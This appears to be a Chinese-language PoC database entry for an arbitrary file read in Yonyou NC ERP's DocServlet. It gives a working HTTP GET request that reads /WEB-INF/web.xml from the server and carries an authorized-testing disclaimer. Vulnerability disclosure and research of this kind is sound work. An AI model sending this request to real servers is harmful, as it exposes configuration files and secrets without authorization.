---
title: 用友nc DocServlet 任意文件读取
cve: ''
severity: 高危
type: 任意文件读取
vendor: 用友
product: 用友NC
published: '2023-11-10'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-5445.html
biupoc_url: https://poc.biu.life/ti/jE0jPcjxRpWraQXHmuLDPgzTX-mJSZ8zBUHih05MpVbxvwSUvJpIe4am_5hcxZR1VkB3PuvG0U5Yys2qS0zTeNo
references:
- https://www.ddpoc.com/DVB-2023-5445.html
---

# 用友nc DocServlet 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jE0jPcjxRpWraQXHmuLDPgzTX-mJSZ8zBUHih05MpVbxvwSUvJpIe4am_5hcxZR1VkB3PuvG0U5Yys2qS0zTeNo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：用友NC
- **收录日期**：2023-11-10
- **PoC 状态**：Public

## 描述

用友NC是一种企业级ERP软件，提供全面的财务、采购、库存、销售、生产等管理模块，以及人力资源与薪资、客户关系管理等辅助功能。用友NC可支持多个行业的企业，如制造业、零售业、服务业等。攻击者可以通过该漏洞读取服务器文件。

## PoC

```http
GET /servlet/~webrt/nc.uap.lfw.file.action.DocServlet?disp=/WEB-INF/web.xml HTTP/1.1
```

独立文件：[`pocs/2023/2023_用友nc-docservlet-任意文件读取.http`](../../pocs/2023/2023_用友nc-docservlet-任意文件读取.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-5445.html
